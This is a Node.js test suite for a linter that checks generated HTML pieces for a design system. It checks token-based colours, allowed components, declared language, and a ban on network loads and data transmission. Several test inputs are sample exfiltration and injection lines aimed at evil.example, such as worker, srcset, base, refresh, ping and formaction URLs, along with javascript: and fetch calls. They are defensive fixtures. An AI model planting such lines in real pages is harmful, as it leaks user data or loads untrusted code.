import { test } from "node:test";
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { spawnSync } from "node:child_process";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { checkGenerated, loadRules } from "../lib/generated.mjs";

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
const rules = await loadRules(root);

const { version } = JSON.parse(await readFile(path.join(root, "package.json"), "utf8"));
const CDN = `https://cdn.jsdelivr.net/gh/idcesares/The-Membrane@${version}/`;
const CSS = `${CDN}membrane.css`;
const piece = ({ lang = ' lang="en"', idea = '<meta name="membrane-idea" content="A route drawn twice keeps different details.">', head = "", body = "" } = {}) => `<!DOCTYPE html>
<html${lang}>
<head>
  <meta charset="UTF-8">
  ${idea}
  <title>Two routes</title>
  <link rel="stylesheet" href="${CSS}">
  ${head}
</head>
<body>
  <main class="mp-container">
    <button class="mp-button" data-variant="secondary" type="button">Compare</button>
    <svg viewBox="0 0 10 10" role="img" aria-label="Route"><path d="M0 0L10 10" fill="none" stroke="var(--color-digital-text)"/></svg>
    ${body}
  </main>
</body>
</html>`;
const check = (html) => checkGenerated(html, "piece.html", rules);
const fails = (html, pattern) => {
  const errors = check(html);
  assert.ok(errors.some((e) => pattern.test(e)), `expected ${pattern}, got:\n${errors.join("\n") || "(no errors)"}`);
};

test("a minimal generated piece passes", () => {
  assert.deepEqual(check(piece()), []);
});

test("raw colors in SVG paint attributes fail", () => {
  fails(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><rect width="4" height="4" fill="#fff"/></svg>' }), /fill/);
  fails(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><rect width="4" height="4" stroke="red"/></svg>' }), /stroke/);
});

test("every style attribute and style block follows the token contract", () => {
  fails(piece({ body: '<p style="color: #1a1b1f">Text</p>' }), /style/);
  fails(piece({ head: "<style>.a { --brand: var(--color-text-primary); }</style><style>.b { color: red; }</style>" }), /style/);
  assert.deepEqual(check(piece({ head: "<style>.a { --piece-ink: var(--color-text-primary); color: var(--piece-ink); }</style>" })), []);
});

test("only Membrane may be loaded over the network", () => {
  fails(piece({ head: '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">' }), /network/);
  fails(piece({ head: '<script src="https://cdn.jsdelivr.net/gh/someone/else@1.0.0/x.js"></script>' }), /network/);
  fails(piece({ head: "<style>.a { background-image: url(https://example.com/a.png); }</style>" }), /network/);
  assert.deepEqual(check(piece({ head: `<script src="${CDN}components/membrane.js" defer></script>` })), []);
});

test("a generated piece transmits nothing", () => {
  for (const call of ['fetch("/save")', "new XMLHttpRequest()", 'new WebSocket("wss://x")', 'import("https://x/y.js")', 'navigator.sendBeacon("/x")']) {
    fails(piece({ body: `<script>${call};</script>` }), /transmit/);
  }
});

test("the idea and the language are declared", () => {
  fails(piece({ idea: "" }), /membrane-idea/);
  fails(piece({ idea: '<meta name="membrane-idea" content=" ">' }), /membrane-idea/);
  fails(piece({ lang: "" }), /lang/);
});

test("markup uses only what the components implement", () => {
  fails(piece({ body: '<div class="mp-nope"></div>' }), /mp-nope/);
  fails(piece({ body: '<button class="mp-button" data-variant="loud" type="button">Go</button>' }), /loud/);
  fails(piece({ body: '<img src="data:image/png;base64,AA==">' }), /alt/);
  fails(piece({ body: '<p id="a"></p><p id="a"></p>' }), /already used/);
});

test("sample content keeps Isaac's name away from offerings", () => {
  fails(piece({ body: "<p>Isaac runs a workshop for teachers.</p>" }), /offering/);
});

test("static module imports and workers count as network loads", () => {
  fails(piece({ body: '<script type="module">import confetti from "https://esm.sh/canvas-confetti@1";</script>' }), /network/);
  fails(piece({ body: '<script type="module">import "https://unpkg.com/x";</script>' }), /network/);
  fails(piece({ body: "<script type=\"module\">export { a } from 'https://unpkg.com/x';</script>" }), /network/);
  fails(piece({ body: '<script>new Worker("https://evil.example/w.js");</script>' }), /network/);
});

test("unquoted and quote-containing attributes are read", () => {
  fails(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><rect width="4" height="4" fill=#fff /></svg>' }), /fill/);
  fails(piece({ body: '<img src=https://evil.example/x.png alt="">' }), /network/);
  fails(piece({ body: '<img alt="a > b" src="https://evil.example/x.png">' }), /network/);
  fails(piece({ body: "<button class=\"mp-button\" type=\"button\" onclick=\"if (1 > 0) fetch('/x')\">Go</button>" }), /transmit/);
  assert.deepEqual(check(piece({ lang: " lang=en" })), []);
});

test("srcset, base, refresh, ping, formaction and javascript: URLs are checked", () => {
  fails(piece({ body: '<img src="data:image/png;base64,AA==" srcset="https://evil.example/x.png 2x" alt="">' }), /network/);
  fails(piece({ head: '<base href="https://evil.example/">' }), /base/);
  fails(piece({ head: '<meta http-equiv="refresh" content="0;url=https://evil.example/">' }), /refresh/);
  fails(piece({ body: '<a href="#a" ping="https://evil.example/">A</a>' }), /transmit/);
  fails(piece({ body: '<form><button class="mp-button" type="submit" formaction="https://evil.example/">Send</button></form>' }), /transmit/);
  fails(piece({ body: '<a href="javascript:fetch(1)">A</a>' }), /javascript/);
});

test("single-quoted markup is linted like double-quoted markup", () => {
  assert.deepEqual(check(piece({ body: "<button class='mp-button' data-variant='secondary' type='button'>Go</button>" })), []);
  fails(piece({ body: "<div class='mp-nope'></div>" }), /mp-nope/);
});

test("SVG paint attributes follow the full token contract", () => {
  fails(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><rect width="4" height="4" fill="var(--color-terracotta)"/></svg>' }), /primitive/);
  fails(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><rect width="4" height="4" fill="var(--nope)"/></svg>' }), /--nope/);
  assert.deepEqual(check(piece({ body: '<svg viewBox="0 0 4 4" aria-hidden="true"><defs><linearGradient id="g"><stop offset="0" stop-color="var(--color-passage-start)"/></linearGradient></defs><rect width="4" height="4" fill="url(#g)"/></svg>' })), []);
});

test("the CDN pin must be the version these rules describe", async () => {
  const other = version === "1.0.0" ? "1.0.1" : "1.0.0";
  fails(piece({ head: `<script src="https://cdn.jsdelivr.net/gh/idcesares/The-Membrane@${other}/components/membrane.js" defer></script>` }), /network/);
  assert.deepEqual(check(piece({ head: `<script src="https://cdn.jsdelivr.net/gh/idcesares/The-Membrane@${version}/components/membrane.js" defer></script>` })), []);
  // Pieces written before the repository rename keep passing.
  assert.deepEqual(check(piece({ head: `<script src="https://cdn.jsdelivr.net/gh/idcesares/The-Membrane-Palette@${version}/components/membrane.js" defer></script>` })), []);
});

test("the starter and the specimen pass", async () => {
  for (const file of ["examples/generative-starter.html", "examples/generated-specimen.html"]) {
    assert.deepEqual(checkGenerated(await readFile(path.join(root, file), "utf8"), file, rules), []);
  }
});

test("the command line reports failures and exits non-zero", () => {
  const ok = spawnSync(process.execPath, ["scripts/check-generated.mjs", "examples/generative-starter.html"], { cwd: root, encoding: "utf8" });
  assert.equal(ok.status, 0, ok.stdout + ok.stderr);
  const none = spawnSync(process.execPath, ["scripts/check-generated.mjs"], { cwd: root, encoding: "utf8" });
  assert.notEqual(none.status, 0);
});
